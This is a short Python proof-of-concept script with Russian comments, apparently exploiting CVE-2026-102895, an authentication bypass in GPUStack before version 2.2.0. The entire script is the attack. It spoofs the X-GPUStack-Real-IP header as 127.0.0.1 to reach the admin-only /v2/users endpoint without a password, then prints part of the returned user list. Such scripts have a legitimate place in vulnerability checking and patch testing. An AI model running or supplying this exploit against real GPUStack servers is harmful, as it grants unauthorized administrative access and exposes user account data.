import requests

# CVE-2026-102895: обход аутентификации в GPUStack < 2.2.0
# подделка X-GPUStack-Real-IP даёт права админа без пароля

target = "http://127.0.0.1"  # адрес GPUStack (порт по умолчанию 80)
url = target + "/v2/users"  # список пользователей, доступен только админу
headers = {"X-GPUStack-Real-IP": "127.0.0.1"}

try:
    response = requests.get(url, headers=headers, timeout=10)
    if response.status_code == 200 and "is_admin" in response.text:
        print("[+] Потенциальная уязвимость обнаружена. Ответ сервера:")
        print(response.text[:200])  # первые 200 символов ответа
    else:
        print("[-] Уязвимость не подтверждена. Код ответа:",
              response.status_code)
except requests.exceptions.ConnectionError:
    print("[-] Сервер недоступен:", target)
